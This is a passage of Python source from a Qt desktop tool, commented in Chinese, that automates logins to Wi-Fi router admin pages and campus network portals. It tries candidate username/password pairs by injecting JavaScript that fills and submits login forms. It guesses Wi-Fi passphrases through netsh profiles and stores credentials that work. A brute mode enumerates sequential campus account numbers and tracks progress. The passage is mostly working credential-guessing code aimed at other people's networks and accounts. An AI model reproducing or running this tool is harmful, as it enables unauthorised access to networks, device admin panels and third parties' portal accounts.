                else:
                    combos += [(a, b) for a in us for b in ps]
            excludes = set(confirmed) | failed
            now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            for u, p in combos:
                if (u, p) in excludes:
                    continue
                conn.execute(
                    "INSERT OR IGNORE INTO cred_experience "
                    "(username, password, status, ok_count, updated_at) "
                    "VALUES (?,?,'new',0,?)", (u, p, now))
            # 已验证成功的组合：保留并优先
            for u, p in set(confirmed):
                conn.execute(
                    "INSERT INTO cred_experience "
                    "(username, password, status, ok_count, updated_at) "
                    "VALUES (?,?,'ok',1,?) ON CONFLICT(username, password) "
                    "DO UPDATE SET status='ok', ok_count=ok_count+1",
                    (u, p, now))
            conn.commit()
            conn.close()
        except sqlite3.Error:
            pass

    def _cred_exp_candidates(self, limit=12):
        """取出候选：已验证成功的排最前，其后是待试组合。"""
        try:
            conn = db_connect(self.db_path)
            self._cred_exp_ensure(conn)
            rows = conn.execute(
                "SELECT username, password FROM cred_experience "
                "ORDER BY CASE status WHEN 'ok' THEN 0 ELSE 1 END, "
                "ok_count DESC, rowid LIMIT ?", (int(limit),)).fetchall()
            conn.close()
            return [(str(r[0]), str(r[1])) for r in rows]
        except sqlite3.Error:
            return []

    def _cred_exp_mark_ok(self, user, pw, ssid=""):
        """登录成功：保留该组合并优先使用。"""
        try:
            conn = db_connect(self.db_path)
            self._cred_exp_ensure(conn)
            conn.execute(
                "INSERT INTO cred_experience "
                "(username, password, status, ok_count, last_ssid, updated_at) "
                "VALUES (?,?,'ok',1,?,?) ON CONFLICT(username, password) "
                "DO UPDATE SET status='ok', ok_count=ok_count+1, "
                "last_ssid=excluded.last_ssid, updated_at=excluded.updated_at",
                (user or "", pw or "", ssid or "",
                 datetime.now().strftime("%Y-%m-%d %H:%M:%S")))
            conn.commit()
            conn.close()
        except sqlite3.Error:
            pass

    def _cred_exp_mark_fail(self, user, pw):
        """登录失败：直接从全局经验模型中删除，不再重试。"""
        try:
            conn = db_connect(self.db_path)
            self._cred_exp_ensure(conn)
            conn.execute("DELETE FROM cred_experience "
                         "WHERE username=? AND password=?",
                         (user or "", pw or ""))
            conn.commit()
            conn.close()
        except sqlite3.Error:
            pass

    def _sec_agent_login(self):
        """agent 自动登录: 导航到管理页→逐个候选密码提交→验证是否进入管理界面→失败自动刷新重试。"""
        if not HAVE_WEBENGINE or self.web is None:
            self._sec_log_line("浏览器不可用（QtWebEngine 未安装）")
            return
        r, row = self._sec_selected_result(pick=True)
        if r is None:
            # 动态修正：表格刷新后选择丢失时，回退到上一次选中的网络
            last = getattr(self, "_sec_last_bssid", None)
            row = next((i for i, x in enumerate(self.sec_results)
                        if last and x[1] == last), -1)
            if row >= 0:
                self._sec_select_result(row)
                self._sec_log_line("[agent] 选择已随刷新丢失，已自动恢复上次选中的网络")
        if not (0 <= row < len(self.sec_results)):
            self._sec_log_line("请先在上栏选择要验证的网络")
            return
        bssid = self.sec_results[row][1]
        ssid = (self.sec_results[row][0] or "")
        self._sec_last_bssid = bssid
        # 组装候选登录地址：经验库 > 白名单 > 当前网段网关 > 常见管理地址
        ips = self._sec_candidate_ips(bssid, ssid)
        if not ips:
            self._sec_log_line("无法确定候选登录地址，请先在经验库补充登录 IP")
            return
        ip = ips[0]
        creds = self._sec_candidate_creds(row)
        # 每次验证限制 Top12 组合，避免切换网络耗时过长
        creds = creds[:12]
        if not creds:
            self._sec_log_line(
                f"[agent] 没有可用的候选账号/口令（无效口令已排除），"
                f"请先在经验库补充 {ssid} 的登录凭证")
            return
        if getattr(self, "_sec_creds_source", "") == "经验库已验证账号":
            note = "（使用经验库已验证账号）"
        else:
            note = "（来源：全局经验模型，失败即删除、成功即保留）"
        self._sec_log_line(
            f"[agent] 开始对 {ssid} 自动登录验证，{len(creds)} 组候选账号/口令{note}\n"
            f"[agent] 候选登录地址（依次探测）: {', '.join(ips)}")
        self._sec_agent_state = {"ip": ip, "ips": list(ips), "pws": list(creds),
                                 "idx": 0, "ssid": ssid,
                                 "bssid": bssid,
                                 "security": self.sec_results[row][4],
                                 "checking": False, "cur_pw": "", "cur_user": "",
                                 "identity_ok": False, "identity_unknown": False,
                                 "bad_ips": []}
        # 探测候选地址是否可达；均不可达时先自动切换 WiFi（候选密码），再引导手动
        self._sec_probe_waiting = True
        self._sec_auto_switched = False
        self._sec_manual_watch = False
        self._sec_log_line(
            f"[agent] 正在探测 {ssid} 的候选登录地址是否可达…\n"
            f"均不可达时将自动尝试用候选密码连接该网络；"
            f"若自动切换失败，请手动将电脑 Wi-Fi 切换到目标网络 "
            f"{ssid or '(隐藏网络)'}。")
        threading.Thread(target=self._sec_probe_candidates, daemon=True).start()

    def _on_sec_probe(self, ok):
        """候选地址探测结果：可达则开始登录验证，不可达则自动切换 WiFi 或提示手动。"""
        if not getattr(self, "_sec_agent_state", None):
            return
        if ok:
            self._sec_probe_waiting = False
            self._sec_log_line(
                f"[agent] 目标网络已可达 ({self._sec_agent_state['ip']})，"
                f"开始登录验证")
            self._sec_agent_navigate()
            return
        if not getattr(self, "_sec_probe_waiting", False):
            return
        # 第一次不可达：仅在用户开启「自动切换WiFi」时自动切换
        if not getattr(self, "_sec_auto_switched", False):
            if not (hasattr(self, "sec_auto_wifi") and self.sec_auto_wifi.isChecked()):
                self._sec_auto_switched = True
                self._sec_log_line(
                    "[agent] 自动切换 WiFi 未开启（默认关闭），请手动将电脑 WiFi "
                    "切换到目标网络；连接后将自动继续登录验证")
                if not getattr(self, "_sec_manual_watch", False):
                    self._sec_manual_watch = True
                    threading.Thread(target=self._sec_wait_manual_join,
                                     daemon=True).start()
                return
            self._sec_auto_switched = True
            self._sec_log_line(
                "[agent] 目标网络不可达，尝试自动切换 Wi-Fi（使用候选密码）…")
            threading.Thread(target=self._sec_auto_switch, daemon=True).start()
            return
        self._sec_log_line(
            "[agent] 目标网络仍不可达，请检查电脑 Wi-Fi 是否已连接到目标网络"
            "（连接后无需任何操作，将自动继续）")
        if not getattr(self, "_sec_manual_watch", False):
            self._sec_manual_watch = True
            threading.Thread(target=self._sec_wait_manual_join,
                             daemon=True).start()

    def _sec_wait_manual_join(self):
        """等待用户手动切换到目标网络；一旦可达自动继续登录验证。"""
        st = getattr(self, "_sec_agent_state", None)
        if not st:
            return
        end = time.time() + 600  # 最多等待 10 分钟
        while time.time() < end:
            if getattr(self, "_sec_agent_state", None) is not st:
                return
            valid = [ip for ip in (st.get("ips") or [st.get("ip")])
                     if ip not in (st.get("bad_ips") or [])]
            ip = self._sec_first_reachable(valid, 2)
            if ip:
                st["ip"] = ip
                self._sec_log_line(
                    f"[agent] 检测到目标网络已可达 ({ip})，自动继续登录验证")
                self.sig_sec_probe.emit(True)
                return
            time.sleep(3)

    # ---- 自动 WiFi 切换（netsh，需管理员权限）----
    def _sec_wifi_escape(self, s):
        return (s.replace("&", "&amp;").replace("<", "&lt;")
                .replace(">", "&gt;").replace('"', "&quot;"))

    def _sec_wifi_current_ssid(self):
        """返回当前电脑连接的 WiFi SSID（netsh 解析）。"""
        try:
            r = subprocess.run(["netsh", "wlan", "show", "interfaces"],
                               capture_output=True, text=True, timeout=10)
            for line in r.stdout.splitlines():
                if "SSID" in line and "BSSID" not in line:
                    return line.split(":", 1)[1].strip()
        except Exception:
            pass
        return None

    def _sec_wifi_try_connect(self, ssid, pw):
        """用 netsh 创建 profile 并连接目标 WiFi。返回是否发出连接命令成功。"""
        ssid_e = self._sec_wifi_escape(ssid)
        pw_e = self._sec_wifi_escape(pw or "")
        mode = _sec_of(self._sec_agent_state.get("security", ""))[0]
        if mode == "open":
            xml = (
                '<?xml version="1.0"?>'
                '<WLANProfile xmlns="http://www.microsoft.com/networking/WLAN/profile/v1">'
                f'<name>{ssid_e}</name><SSIDConfig><SSID><name>{ssid_e}</name></SSID>'
                f'</SSIDConfig><connectionType>ESS</connectionType>'
                f'<connectionMode>manual</connectionMode>'
                f'<MSM><security><authEncryption><authentication>open</authentication>'
                f'<encryption>none</encryption><useOneX>false</useOneX></authEncryption>'
                f'</security></MSM></WLANProfile>')
        else:
            xml = (
                '<?xml version="1.0"?>'
                '<WLANProfile xmlns="http://www.microsoft.com/networking/WLAN/profile/v1">'
                f'<name>{ssid_e}</name><SSIDConfig><SSID><name>{ssid_e}</name></SSID>'
                f'</SSIDConfig><connectionType>ESS</connectionType>'
                f'<connectionMode>manual</connectionMode>'
                f'<MSM><security><authEncryption><authentication>WPA2PSK</authentication>'
                f'<encryption>AES</encryption><useOneX>false</useOneX></authEncryption>'
                f'<sharedKey><keyType>passPhrase</keyType><protected>false</protected>'
                f'<keyMaterial>{pw_e}</keyMaterial></sharedKey>'
                f'</security></MSM></WLANProfile>')
        path = None
        try:
            fd, path = tempfile.mkstemp(suffix=".xml")
            with os.fdopen(fd, "w", encoding="utf-8") as f:
                f.write(xml)
            subprocess.run(
                ["netsh", "wlan", "add", "profile", f"filename={path}"],
                capture_output=True, text=True, timeout=15)
            r = subprocess.run(
                ["netsh", "wlan", "connect", f"name={ssid}", f"ssid={ssid}"],
                capture_output=True, text=True, timeout=15)
            return ("已成功完成" in (r.stdout or "")
                    or "successfully" in (r.stdout or "").lower())
        except Exception:
            return False
        finally:
            if path:
                try:
                    os.unlink(path)
                except OSError:
                    pass

    def _sec_wifi_profiles(self):
        """读取系统已保存的 WiFi 配置名列表。"""
        try:
            r = subprocess.run(
                ["netsh", "wlan", "show", "profiles"],
                capture_output=True, text=True, encoding="gbk",
                errors="ignore", timeout=10)
            names = []
            for line in (r.stdout or "").splitlines():
                if ":" in line:
                    v = line.split(":", 1)[1].strip()
                    if v:
                        names.append(v)
            return names
        except Exception:
            return []

    def _sec_wifi_connect_saved(self, ssid):
        """直接使用系统已保存的 WiFi 配置连接（无需密码）。"""
        try:
            r = subprocess.run(
                ["netsh", "wlan", "connect", f"name={ssid}", f"ssid={ssid}"],
                capture_output=True, text=True, encoding="gbk",
                errors="ignore", timeout=20)
            out = ((r.stdout or "") + (r.stderr or "")).lower()
            return ("已成功" in out or "successfully" in out)
        except Exception:
            return False

    def _sec_wifi_wait(self, ssid, timeout=15):
        """等待系统真正连接到目标 SSID。"""
        end = time.time() + timeout
        while time.time() < end:
            cur = self._sec_wifi_current_ssid()
            if cur and cur.lower() == ssid.lower():
                return True
            time.sleep(1)
        return False

    def _sec_auto_switch(self):
        """后台线程：自动完成 WiFi 选择与连接，成功则继续登录验证。"""
        st = getattr(self, "_sec_agent_state", None)
        if not st:
            return
        ssid = st.get("ssid") or ""
        if not ssid:
            self._sec_log_line("[agent] 隐藏网络无法自动切换，请手动连接")
            self.sig_sec_probe.emit(False)
            return
        cur = self._sec_wifi_current_ssid()
        if cur and cur.lower() == ssid.lower():
            self._sec_log_line(
                f"[agent] 已连接目标网络 {ssid}，但登录地址暂不可达，继续等待")
            time.sleep(3)
            self.sig_sec_probe.emit(False)
            return

        valid_ips = [ip for ip in (st.get("ips") or [st.get("ip")])
                     if ip not in (st.get("bad_ips") or [])]

        def probe_after_connect(label):
            for _ in range(6):  # 最多等 12s 建立连接并探测候选登录地址
                time.sleep(2)
                ip = self._sec_first_reachable(valid_ips, 2)
                if ip:
                    st["ip"] = ip
                    self._sec_log_line(
                        f"[agent] 已自动切换到 {ssid}（{label}），"
                        f"登录地址可达: http://{ip}/")
                    self.sig_sec_probe.emit(True)
                    return True
            return False

        # 1) 优先使用系统已保存的配置：无需密码，最可靠的自动选择
        try:
            saved = [n for n in self._sec_wifi_profiles()
                     if n.lower() == ssid.lower()]
        except Exception:
            saved = []
        if saved:
            self._sec_log_line(
                f"[agent] 检测到系统已保存 {ssid} 的 WiFi 配置，自动连接…")
            if self._sec_wifi_connect_saved(ssid) and self._sec_wifi_wait(ssid, 15):
                if probe_after_connect("已保存配置"):
                    return
                self._sec_log_line(
                    f"[agent] 已切换到 {ssid}，但登录地址仍不可达，继续尝试")
            else:
                self._sec_log_line(
                    f"[agent] 已保存配置连接 {ssid} 失败，改用候选密码尝试")

        # 2) 用候选密码逐个尝试连接
        pws_seen = []
        for cred in st["pws"]:
            if cred[1] not in pws_seen:
                pws_seen.append(cred[1])
        for pw in pws_seen:
            self._sec_log_line(
                f"[agent] 尝试自动连接 {ssid}，WiFi 密码: {pw or '(无密码)'}")
            ok = self._sec_wifi_try_connect(ssid, pw)
            if not ok:
                self._sec_log_line(
                    "[agent] netsh 切换失败（可能需要管理员权限），请手动连接")
                break
            if self._sec_wifi_wait(ssid, 12) and probe_after_connect(
                    f"密码 {pw or '(无密码)'}"):
                return
            self._sec_log_line(
                f"[agent] 密码 '{pw or '(无密码)'}' 连接后登录地址仍不可达，"
                f"尝试下一个")
        self._sec_log_line(
            "[agent] 自动切换未成功，正在打开系统 WiFi 列表，"
            "请选择目标网络后自动继续")
        self._sec_open_wifi_panel()
        self.sig_sec_probe.emit(False)

    def _sec_open_wifi_panel(self):
        """打开 Windows 系统 WiFi 选择面板，便于手动选择目标网络。"""
        try:
            os.startfile("ms-availablenetworks:")
        except Exception:
            pass

    def _sec_agent_navigate(self):
        """目标网络已可达：导航到管理页并挂接加载完成信号。"""
        if not HAVE_WEBENGINE or self.web is None:
            self._sec_log_line("浏览器不可用（QtWebEngine 未安装）")
            return
        if not getattr(self, "_sec_load_hooked", False):
            self.web.loadFinished.connect(self._sec_agent_on_load)
            self._sec_load_hooked = True
        self.web.setUrl(_qurl(to_admin_url(self._sec_agent_state['ip'])))

    def _sec_agent_on_load(self, ok):
        """页面加载完成：先确认页面身份，再开始尝试候选口令。"""
        st = getattr(self, "_sec_agent_state", None)
        if not st or st.get("checking"):
            return
        if not st.get("identity_ok") and not st.get("identity_unknown"):
            self._sec_agent_check_identity()
            return
        if st["idx"] >= len(st["pws"]):
            self._sec_log_line("[agent] 候选口令已全部尝试，未确认成功登录")
            return
        self._sec_agent_try_next()

    def _sec_agent_check_identity(self):
        """读取当前页面标题/主机/正文，判断是否真的是目标网络的管理界面。"""
        self.web.page().runJavaScript(
            "(function(){"
            " var body='';"
            " try{body=(document.body&&document.body.innerText||'').slice(0,600);}catch(e){}"
            " return JSON.stringify({url:location.href,host:location.hostname,"
            " title:document.title||'',body:body});"
            "})()", 0, lambda r: self._sec_agent_identity_result(r))

    def _sec_agent_identity_result(self, r):
        """动态修正：识别出页面属于其它网络（如开发板热点）时跳过该候选地址。"""
        st = getattr(self, "_sec_agent_state", None)
        if not st:
            return
        try:
            info = json.loads(r or "{}")
        except ValueError:
            info = {}
        host = (info.get("host") or "").strip()
        title = (info.get("title") or "").strip()
        text = f"{title} {info.get('body') or ''}".lower()
        target = (st.get("ssid") or "").strip().lower()
        # CDN 拦截页（如 Cloudflare Error 1003：不允许直接 IP 访问）：
        # 该地址不是设备管理后台，直接跳过，避免把错误页当成登录页继续尝试
        cand = (st.get("ip") or "").strip()
        cdn_hit = ("error code: 1003" in text or "error 1003" in text
                   or "direct ip access" in text
                   or (not is_portal_url(cand) and is_cdn_placeholder_ip(cand)))
        if cdn_hit:
            st["bad_ips"].append(st["ip"])
            self._sec_log_line(
                f"[动态修正] {st['ip']} 返回 CDN 拦截页（Error 1003：不允许直接 IP "
                f"访问），不是目标网络的管理后台，已跳过并改用下一个候选地址")
            self._sec_agent_next_ip()
            return
        board_ip = (self.board_host.text().strip()
                    if hasattr(self, "board_host") else "") or "192.168.4.1"
        board_hit = (host == board_ip or BOARD_SSID.lower() in text
                     or "esp32" in text or "wifi 分析台" in text)
        matched = bool(target) and target in text
        # 经验库登记的 Portal 认证地址已打开，或页标题为校园上网认证系统：
        # 这类页面标题不含 SSID，按目标网络的入口页处理
        portal_page = (is_portal_url(cand) and bool(host) and host == host_of(cand))
        if not matched and (portal_page or any(
                k in title for k in ("上网认证", "认证系统", "校园网", "校园宽带"))):
            matched = True
            self._sec_log_line(
                f"[agent] 已进入经验库登记的 Portal 认证页（标题: {title or '?'}），"
                f"按目标网络 {st.get('ssid') or '?'} 记录")
        if board_hit and not matched:
            st["bad_ips"].append(st["ip"])
            self._sec_log_line(
                f"[动态修正] {st['ip']} 实际是开发板/其它设备的页面"
                f"（标题: {title or '?'}），并非目标网络 {st.get('ssid') or '?'}，"
                f"已跳过并自动改用下一个候选地址")
            self._sec_agent_next_ip()
            return
        if matched:
            st["identity_ok"] = True
            self._sec_log_line(
                f"[agent] 页面身份已确认属于目标网络 {st.get('ssid') or '?'}"
                f"（标题: {title or '?'}），开始尝试候选账号/口令")
        else:
            st["identity_unknown"] = True
            self._sec_log_line(
                f"[agent] 页面未明确标识目标网络（标题: {title or '?'}），"
                f"继续尝试，但验证成功也不会写入经验库")
        self._sec_agent_try_next()

    def _sec_agent_next_ip(self):
        """跳过无效地址后，在后台从剩余候选里找下一个可达地址。"""
        st = getattr(self, "_sec_agent_state", None)
        if not st:
            return
        st["identity_ok"] = False
        st["identity_unknown"] = False
        remaining = [ip for ip in st.get("ips", []) if ip not in st.get("bad_ips", [])]
        if not remaining:
            self._sec_log_line(
                "[动态修正] 候选登录地址均不属于目标网络，"
                "将尝试自动连接目标网络后重新探测")
            self._sec_probe_waiting = True
            self.sig_sec_probe.emit(False)
            return
        threading.Thread(target=self._sec_probe_after_skip,
                         args=(remaining,), daemon=True).start()

    def _sec_probe_after_skip(self, remaining):
        st = getattr(self, "_sec_agent_state", None)
        if not st:
            return
        ip = self._sec_first_reachable(remaining, 2)
        if ip:
            st["ip"] = ip
            self._sec_log_line(f"[动态修正] 改用下一个可达候选地址 {to_admin_url(ip)}")
            self.sig_sec_probe.emit(True)
            return
        self._sec_log_line(
            "[动态修正] 剩余候选地址均不可达，尝试自动连接目标网络后重新探测")
        self._sec_probe_waiting = True
        self.sig_sec_probe.emit(False)

    def _sec_agent_try_next(self):
        st = getattr(self, "_sec_agent_state", None)
        if not st:
            return
        if st["idx"] >= len(st["pws"]):
            self._sec_log_line("[agent] 候选口令已全部尝试，未确认成功登录")
            return
        cred = st["pws"][st["idx"]]
        user, pw = cred[0], cred[1]
        st["idx"] += 1
        st["checking"] = True
        st["cur_user"] = user
        st["cur_pw"] = pw
        js = (
            "(function(){"
            " var USR=" + json.dumps(user) + ";"
            " var PW=" + json.dumps(pw) + ";"
            " function findEl(doc, isPw){"
            "  if(!doc)return null;"
            "  function vis(el){"
            "   if(!el)return false;"
            "   var t=(el.type||'').toLowerCase();"
            "   if(t==='hidden'||t==='button'||t==='submit'||t==='reset'||el.disabled)"
            "    return false;"
            "   return !!(el.offsetWidth||el.offsetHeight||el.getClientRects().length);"
            "  }"
            "  function isText(el){"
            "   var t=(el.type||'text').toLowerCase();"
            "   return t==='text'||t==='email'||t==='tel'||t==='number'||t==='search';"
            "  }"
            "  var ins=doc.querySelectorAll('input');"
            "  if(isPw){"
            "   var p=doc.querySelector('input[type=password]');"
            "   if(p&&vis(p))return p;"
            "   for(var i=0;i<ins.length;i++){"
            "    var el=ins[i];"
            "    if(!vis(el))continue;"
            "    var n=((el.name||'')+' '+(el.id||'')+' '+(el.placeholder||'')).toLowerCase();"
            "    if(n.indexOf('pwd')>=0||n.indexOf('pass')>=0||n.indexOf('密码')>=0)"
            "     return el;"
            "   }"
            "   return null;"
            "  }"
            # 用户名：以密码框为锚点，优先取它前面的可见文本框，避免误选登录按钮
            "  var pw=doc.querySelector('input[type=password]');"
            "  var scope=(pw&&pw.closest('form'))||doc;"
            "  var fields=scope.querySelectorAll('input');"
            "  var fallback=null;"
            "  for(var j=0;j<fields.length;j++){"
            "   var f2=fields[j];"
            "   if(!vis(f2)||!isText(f2))continue;"
            "   if(!fallback)fallback=f2;"
            "   if(pw&&(f2.compareDocumentPosition(pw)&4))return f2;"
            "  }"
            "  return fallback;"
            " }"
            " function findAny(isPw){"
            "  var el=findEl(document,isPw);"
            "  if(el)return el;"
            "  var frames=document.querySelectorAll('iframe');"
            "  for(var f=0;f<frames.length;f++){"
            "   try{var fd=frames[f].contentDocument||frames[f].contentWindow.document;"
            "    el=findEl(fd,isPw);if(el)return el;}catch(e){}"
            "  }"
            "  return null;"
            " }"
            " function diag(){"
            "  var lines=[];"
            "  function scan(doc,pre){"
            "   if(!doc)return;var ins=doc.querySelectorAll('input');"
            "   for(var i=0;i<ins.length&&lines.length<15;i++){"
            "    var it=ins[i];lines.push(pre+'input#'+i+' name='+(it.name||'')"
            "    +' type='+(it.type||'')+' id='+(it.id||'')+' ph='+(it.placeholder||''));"
            "   }"
            "  }"
            "  scan(document,'');"
            "  var frames=document.querySelectorAll('iframe');"
            "  for(var f=0;f<frames.length&&f<3;f++){"
            "   try{scan(frames[f].contentDocument,'[iframe'+f+']');}catch(e){}"
            "  }"
            "  return lines.join(' | ');"
            " }"
            " return new Promise(function(resolve){"
            "  var attempts=0;"
            "  function tryOnce(){"
            "   attempts++;var p=findAny(true);"
            "   if(!p){"
            "    if(attempts<15){setTimeout(tryOnce,250);return;}"
            "    resolve(JSON.stringify({ok:0,status:'no-password-field',info:diag()}));"
            "    return;"
            "   }"
            "   var u=findAny(false);"
            "   if(u){u.value=USR;"
            "    u.dispatchEvent(new Event('input',{bubbles:true}));"
            "    u.dispatchEvent(new Event('change',{bubbles:true}));}"
            "   p.value=PW;"
            "   p.dispatchEvent(new Event('input',{bubbles:true}));"
            "   p.dispatchEvent(new Event('change',{bubbles:true}));"
            # 校园 Portal 走 JS 登录函数（内部做加密后再提交），优先调用
            "   if(typeof window.onPwdLogin==='function'){"
            "    try{window.onPwdLogin();"
            "     resolve(JSON.stringify({ok:1,status:'submitted-fn'}));return;}catch(e){}"
            "   }"
            "   var sb=document.querySelector('#password_submitBtn,#loginBtn,#submitBtn');"
            "   if(sb){sb.click();"
            "    resolve(JSON.stringify({ok:1,status:'submitted-idbtn'}));return;}"
            "   var f=p.closest('form');"
            "   if(f){var b=f.querySelector('button[type=submit],input[type=submit],button');"
            "    if(b){b.click();resolve(JSON.stringify({ok:1,status:'submitted-click'}));return;}}"
            "   var btns=document.querySelectorAll('button,input[type=button],input[type=submit]');"
            "   for(var i=0;i<btns.length;i++){"
            "    var txt=(btns[i].textContent||btns[i].value||'').toLowerCase();"
            "    if(txt.indexOf('登录')>=0||txt.indexOf('login')>=0||txt.indexOf('sign in')>=0"
            "||txt.indexOf('log in')>=0||txt.indexOf('submit')>=0"
            "||txt.indexOf('确定')>=0||txt.indexOf('确认')>=0){"
            "     btns[i].click();resolve(JSON.stringify({ok:1,status:'submitted-login-btn'}));return;}}"
            "   if(f){f.submit();resolve(JSON.stringify({ok:1,status:'submitted-form'}));return;}"
            "   p.dispatchEvent(new KeyboardEvent('keydown',{key:'Enter',code:'Enter',bubbles:true}));"
            "   p.dispatchEvent(new KeyboardEvent('keyup',{key:'Enter',code:'Enter',bubbles:true}));"
            "   document.dispatchEvent(new KeyboardEvent('keydown',{key:'Enter',code:'Enter',bubbles:true}));"
            "   document.dispatchEvent(new KeyboardEvent('keyup',{key:'Enter',code:'Enter',bubbles:true}));"
            "   resolve(JSON.stringify({ok:1,status:'submitted-enter'}));"
            "  }"
            "  tryOnce();"
            " });"
            "})()")
        self.web.page().runJavaScript(js, 0, self._sec_agent_on_try)
        # 超时保护：10 秒内无任何回调则强制判定失败并刷新，避免浏览器一直卡住
        QTimer.singleShot(10000, self._sec_agent_force_judge)

    def _sec_agent_force_judge(self):
        """兜底超时：JS 无响应时强制判定失败并刷新页面继续。"""
        st = getattr(self, "_sec_agent_state", None)
        if not st or not st.get("checking"):
            return
        st["checking"] = False
        pw = st.get("cur_pw", "")
        user = st.get("cur_user", "")
        self._sec_log_line(
            f"[agent] #{st['idx']} 账号 '{user or '(空)'}'/口令 '{pw or '(空)'}' "
            f"超时无响应，判定失败并刷新页面")
        self._sec_agent_after_fail()

    def _sec_agent_on_try(self, result):
        st = getattr(self, "_sec_agent_state", None)
        if not st:
            return
        pw = st.get("cur_pw", "")
        user = st.get("cur_user", "")
        label = f"{user or '(空)'}/{pw or '(空)'}"
        # 兼容新旧两种返回格式：新格式为 JSON 字符串
        status, info = result, ""
        if isinstance(result, str) and result.strip().startswith("{"):
            try:
                r = json.loads(result)
                status = r.get("status") or ""
                info = r.get("info") or ""
            except ValueError:
                status = result
        self._sec_log_line(
            f"[agent] #{st['idx']} 尝试账号/口令 '{label}' → {status or '?'}")
        if status and status != "no-password-field":
            st["form_seen"] = True
        if status == "no-password-field":
            # 页面无密码框（可能已登录或非登录页），记录诊断
            st["checking"] = False
            if info:
                self._sec_log_line(f"[agent] 页面输入框诊断: {info[:220]}")
            if st["idx"] == 0 and not st.get("form_seen"):
                # 首轮就没有任何登录表单：判定为管理界面未启用登录认证
                st["no_auth"] = True
                self._sec_log_line(
                    "[agent] 目标管理界面未发现登录表单，判定为「未启用登录认证」："
                    "任何人连接该网络后可直接进入管理后台（高风险）。"
                    "已停止口令尝试，且不写入经验库")
                self._sec_tip_restore()
                return
            self._sec_log_line("[agent] 页面未找到密码输入框，刷新页面继续")
            self._sec_agent_after_fail()
            return
        # 等待跳转判定（Portal 登录 + 页面跳转约需 2-3 秒）
        st["wait_n"] = 0
        QTimer.singleShot(3000, self._sec_agent_check)

    def _sec_agent_check(self):
        st = getattr(self, "_sec_agent_state", None)
        if not st or not st.get("checking"):
            return
        # 检查密码框是否消失（含 iframe）、URL 是否跳转，判定是否进入管理界面
        self.web.page().runJavaScript(
            "(function(){"
            " function hasPwd(doc){"
            "  if(!doc)return false;"
            "  if(doc.querySelector('input[type=password]'))return true;"
            "  var frames=doc.querySelectorAll('iframe');"
            "  for(var f=0;f<frames.length;f++){"
            "   try{var fd=frames[f].contentDocument||frames[f].contentWindow.document;"
            "    if(hasPwd(fd))return true;}catch(e){}"
            "  }"
            "  return false;"
            " }"
            " return JSON.stringify({hasPwd:hasPwd(document), url:location.href,"
            " title:document.title||'',"
            " ready:document.readyState||'',"
            " body:((document.body&&document.body.innerText)||'').slice(0,800)});"
            "})()", 0, self._sec_agent_check_result)

    def _sec_agent_check_result(self, r):
        """页面尚未加载完时继续等待，避免把跳转中的页面误判为登录失败。"""
        st = getattr(self, "_sec_agent_state", None) or {}
        try:
            info = json.loads(r or "{}")
        except ValueError:
            info = {}
        n = int(st.get("wait_n", 0))
        if st.get("checking") and info.get("ready") != "complete" and n < 3:
            st["wait_n"] = n + 1
            QTimer.singleShot(1200, self._sec_agent_check)
            return
        self._sec_agent_judge(r)

    def _sec_agent_judge(self, r):
        st = getattr(self, "_sec_agent_state", None)
        if not st or not st.get("checking"):
            return
        st["checking"] = False
        try:
            info = json.loads(r or "{}")
        except ValueError:
            info = {}
        pw = st.get("cur_pw", "")
        user = st.get("cur_user", "")
        url = info.get("url", "")
        has_pwd = info.get("hasPwd", True)
        title = info.get("title", "")
        body = info.get("body", "") or ""
        # 无密码框即认为已离开登录页、进入管理界面 => 登录成功
        success = not has_pwd
        # 撞号模式更严格：必须出现成功标志，避免把错误页当成登录成功
        if success and st.get("mode") == "brute" and not self._jisu_success_mark(url, body):
            self._sec_log_line(
                f"[fcc] {user or '(空)'}/{pw or '(空)'} 已离开登录页但无成功标志"
                f"（标题: {title or '?'} URL: {url or '?'}），按失败处理")
            self._sec_agent_after_fail()
            return
        if success:
            verified = bool(st.get("identity_ok"))
            self._sec_log_line(
                f"[agent] 账号 '{user or '(空)'}'/口令 '{pw}' 登录成功，"
                f"已进入管理界面 (URL: {url or '?'} 标题: {title or '?'})！"
                + ("账号/密码已写入经验库" if verified
                   else "但页面未能确认属于目标网络，本次不写入经验库"))
            if verified:
                if st.get("mode") == "brute":
                    self._jisu_store_group(user, pw)
                else:
                    self._sec_store_password(user, pw)
                # 全局经验模型：成功的组合保留并优先
                self._cred_exp_mark_ok(user, pw, st.get("ssid", ""))
            self._sec_tip_restore()
            return
        self._sec_log_line(
            f"[agent] #{st['idx']} 账号/口令 '{user or '(空)'}/{pw or '(空)'}' "
            f"登录失败，刷新页面继续下一个候选")
        if st.get("mode") != "brute" and (user or pw):
            # 全局经验模型：失败的组合直接删除，后续不再尝试
            self._cred_exp_mark_fail(user, pw)
        self._sec_agent_after_fail()

    def _sec_agent_after_fail(self):
        """登录失败：刷新浏览器回到登录页，等待 loadFinished 后尝试下一候选。"""
        st = getattr(self, "_sec_agent_state", None)
        if not st:
            return
        if st["idx"] >= len(st["pws"]):
            if st.get("stopped"):
                return
            if st.get("mode") == "brute":
                self._sec_log_line("[fcc] 本次范围内的账号已全部尝试，未命中")
                self._jisu_running = False
            else:
                self._sec_log_line("[agent] 候选账号/口令已全部尝试，未确认成功登录")
            self._sec_tip_restore()
            return
        if st.get("mode") == "brute":
            # 撞号逐次重新导航到 Portal 地址，避免 reload 触发表单重复提交
            done = st["idx"]
            cur = st.get("cur_user") or ""
            suffix = cur[len(JISU_ACCOUNT_PREFIX):] if cur.startswith(JISU_ACCOUNT_PREFIX) else ""
            if suffix.isdigit():
                self._brute_tried_add(JISU_ACCOUNT_PREFIX, int(suffix))
            left = len(st["pws"]) - done
            per = 2 + self.jisu_interval.value()
            if st.get("gen") == "rand":
                if done and done % 20 == 0:
                    self._sec_log_line(
                        f"[fcc] 进度 {done}/{len(st['pws'])}"
                        f"（随机模式已试 {st.get('tried0', 0) + done} 个），"
                        f"剩余约 {max(1, left * per) // 60} 分钟")
            else:
                next_no = st.get("start_no", 0) + done
                self._brute_state_set(JISU_ACCOUNT_PREFIX, next_no,
                                      st.get("tried0", 0) + done)
                if done and done % 20 == 0:
                    self._sec_log_line(
                        f"[fcc] 进度 {done}/{len(st['pws'])}，已到 {next_no:08d}，"
                        f"剩余约 {max(1, left * per) // 60} 分钟")
            target = _qurl(to_admin_url(st.get("ip") or ""))
            delay = int(self.jisu_interval.value()) * 1000
            if delay > 0:
                QTimer.singleShot(delay, lambda: self.web.setUrl(target))
            else:
                self.web.setUrl(target)
        else:
            self.web.reload()

    def _sec_tip_restore(self):
